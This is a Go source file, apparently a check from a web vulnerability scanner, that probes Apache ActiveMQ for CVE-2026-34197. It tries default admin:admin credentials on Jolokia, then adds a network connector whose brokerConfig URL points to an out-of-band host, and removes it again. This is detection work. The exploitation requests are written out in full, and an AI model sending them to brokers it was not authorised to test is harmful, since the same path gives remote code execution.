package apps

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ActiveMQJolokia{}) }

const ruleActiveMQJolokia = "app.activemq.cve-2026-34197"

// ActiveMQJolokia checks Apache ActiveMQ for CVE-2026-34197 (before 5.19.4
// and 6.2.3): Jolokia lets an operator call the Broker MBean's
// addNetworkConnector, which takes a static:(vm://…?brokerConfig=xbean:URL)
// URI, and the broker loads the Spring file the URL names, so whoever
// reaches Jolokia (anyone on 6.0.0 to 6.1.1, CVE-2024-32114; otherwise
// with the console's credentials, admin:admin as it ships) runs code.
// Exploited in the wild.
//
// It changes the broker's state, so it runs at --level dangerous: on
// ActiveMQ's console, it reaches Jolokia without credentials, or with the
// vendor's admin:admin when refused, finds the broker's name, and stops
// unless no network connector is named NC (the name the broker gives the
// one added). It then adds a connector whose brokerConfig URL names the
// out-of-band host (with --oob; else a closed port on the broker's own
// loopback) and removes NC again at once. The connector accepted is the
// finding (firm); the broker fetching the URL makes it certain. The file
// fetched isn't a Spring file, so nothing is configured.
type ActiveMQJolokia struct{}

func (ActiveMQJolokia) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.activemq-jolokia",
		Name: "Apache ActiveMQ Jolokia addNetworkConnector (CVE-2026-34197)",
		Description: "On ActiveMQ, adds through Jolokia a network connector whose vm:// URI loads a broker configuration from a " +
			"URL (the out-of-band host with --oob), and removes it at once: accepted, or the URL fetched, means whoever reaches " +
			"Jolokia runs code. Changes the broker for a moment.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Dangerous,
		Tags:          []string{"apps", "activemq", "java", "rce", "jolokia"},
		Rules:         []string{ruleActiveMQJolokia},
	}
}

// jolokiaClient sends Jolokia requests with the console's Origin (Jolokia
// checks it) and, once needed, Basic credentials.
type jolokiaClient struct {
	env    *engine.Env
	origin string
	auth   string
}

func (j *jolokiaClient) do(ctx context.Context, method, path string, body any) (*httpx.Exchange, map[string]any) {
	var rdr *bytes.Reader
	if body != nil {
		b, _ := json.Marshal(body)
		rdr = bytes.NewReader(b)
	} else {
		rdr = bytes.NewReader(nil)
	}
	req, err := http.NewRequestWithContext(ctx, method, j.env.Target.ResolveReference(&url.URL{Path: path}).String(), rdr)
	if err != nil {
		return nil, nil
	}
	req.Header.Set("Origin", j.origin)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if j.auth != "" {
		req.Header.Set("Authorization", j.auth)
	}
	ex, err := j.env.HTTP.Do(req)
	if err != nil {
		return nil, nil
	}
	var v map[string]any
	_ = json.Unmarshal(ex.Body, &v)
	return ex, v
}

func (ActiveMQJolokia) Run(ctx context.Context, env *engine.Env) error {
	activemq := false
	for _, ex := range pages(env) {
		if isActiveMQ(ex.Body, ex.Response.Header) {
			activemq = true
			break
		}
	}
	if !activemq {
		ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/admin/"}).String())
		if err != nil || !isActiveMQ(ex.Body, ex.Response.Header) {
			return nil
		}
	}
	j := &jolokiaClient{env: env, origin: env.Target.Scheme + "://" + env.Target.Host}
	ex, _ := j.do(ctx, http.MethodGet, "/api/jolokia/version", nil)
	credentials := "none"
	if ex != nil && ex.Response.StatusCode == http.StatusUnauthorized {
		j.auth = "Basic " + base64.StdEncoding.EncodeToString([]byte("admin:admin"))
		credentials = "admin:admin (the vendor's default)"
		ex, _ = j.do(ctx, http.MethodGet, "/api/jolokia/version", nil)
	}
	if ex == nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	_, found := j.do(ctx, http.MethodGet, "/api/jolokia/search/org.apache.activemq:type=Broker,brokerName=*", nil)
	brokers, _ := found["value"].([]any)
	if len(brokers) == 0 {
		return nil
	}
	mbean, _ := brokers[0].(string)
	if !strings.Contains(mbean, "brokerName=") {
		return nil
	}
	_, existing := j.do(ctx, http.MethodGet, "/api/jolokia/search/"+mbean+",connector=networkConnectors,networkConnectorName=NC", nil)
	if names, _ := existing["value"].([]any); len(names) > 0 || existing["value"] == nil {
		env.Note("ActiveMQ already has a network connector named NC: CVE-2026-34197 not tried (removing the one added would " +
			"take that one)")
		return nil
	}

	var uri, payload string
	sent := &inject.OOBProbe{}
	loc := finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/api/jolokia/"}).String(), Method: http.MethodPost}
	data := map[string]string{"credentials": credentials, "removed": "true"}
	broker := "yawast" + strings.ToLower(inject.Token(8))
	if host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		d := map[string]string{}
		for k, v := range data {
			d[k] = v
		}
		d["shown"] = "the broker fetched the brokerConfig URL of a connector added through Jolokia (the connector was " +
			"removed at once): a Spring file there runs code in the broker"
		return finding.Finding{RuleID: ruleActiveMQJolokia, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, d)}, true
	}); ok {
		uri = "static:(vm://" + broker + "?brokerConfig=xbean:http://" + host + "/yawast.xml)"
	}
	if uri == "" {
		uri = "static:(vm://" + broker + "?brokerConfig=xbean:http://127.0.0.1:1/yawast.xml)"
	}
	add := map[string]any{"type": "exec", "mbean": mbean, "operation": "addNetworkConnector(java.lang.String)", "arguments": []string{uri}}
	b, _ := json.Marshal(add)
	payload = string(b)
	ex, added := j.do(ctx, http.MethodPost, "/api/jolokia/", add)
	if ex == nil {
		return nil
	}
	if name, _ := added["value"].(string); name != "" {
		defer func() {
			_, _ = j.do(context.WithoutCancel(ctx), http.MethodPost, "/api/jolokia/", map[string]any{"type": "exec", "mbean": mbean,
				"operation": "removeNetworkConnector(java.lang.String)", "arguments": []string{name}})
		}()
	} else {
		return nil // refused: 6.2.3 answers "VM scheme is not allowed"
	}
	sent.Sent(ex)
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = `"value":"NC"`
	ev.Data = map[string]string{"shown": "Jolokia's addNetworkConnector accepted a vm:// URI whose brokerConfig loads a " +
		"Spring file from a URL (the connector was removed at once): a file there runs code in the broker"}
	for k, v := range data {
		ev.Data[k] = v
	}
	env.Emit(finding.Finding{RuleID: ruleActiveMQJolokia, Confidence: finding.ConfidenceFirm, Location: loc, Evidence: ev})
	return nil
}
